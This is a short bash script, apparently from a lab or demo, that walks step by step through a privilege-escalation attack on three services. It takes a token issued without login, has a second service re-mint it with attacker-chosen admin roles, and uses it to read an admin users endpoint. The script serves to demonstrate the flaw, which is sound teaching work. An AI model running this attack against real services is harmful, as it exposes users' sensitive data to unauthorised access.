#!/usr/bin/env bash
# Part 1: the attack, step by step, from an attacker who has NO credential.
#   scripts/attack.sh                run it against the services as they are running now
# Read every command: it is the same thing you would type with curl.
set -uo pipefail
source "$(dirname "$0")/env.sh"

step() { printf '\n\033[1m== %s\033[0m\n' "$*"; }

step "1. A hands out a token to anyone who knows a user id (no login, no proof of ownership)"
echo "GET $USER_SVC/user/$ALICE_ID/account/confirm"
TOKEN_A=$(curl -s "$USER_SVC/user/$ALICE_ID/account/confirm" | jq -r .token)
echo "token A payload: $(jwt <<< "$TOKEN_A")"

step "2. That token cannot read the sensitive data on C directly"
echo "GET $FOUNDATION_SVC/admin/users"
curl -s -i -H "Authorization: Bearer $TOKEN_A" "$FOUNDATION_SVC/admin/users" | sed -n '1p;$p'

step "3. B re-mints a token with the rights the attacker asks for"
echo "POST $PRODUCT_SVC/token/upgrade  {roles: [catalog-admin], scope: products:read users:read}"
TOKEN_B=$(curl -s -X POST -H "Authorization: Bearer $TOKEN_A" -H 'content-type: application/json' \
  -d '{"roles":["catalog-admin"],"scope":"products:read users:read"}' "$PRODUCT_SVC/token/upgrade" | jq -r .token)
echo "token B payload: $(jwt <<< "$TOKEN_B")"

step "4. The upgraded token opens the sensitive data on C"
echo "GET $FOUNDATION_SVC/admin/users"
curl -s -H "Authorization: Bearer $TOKEN_B" "$FOUNDATION_SVC/admin/users" | jq .
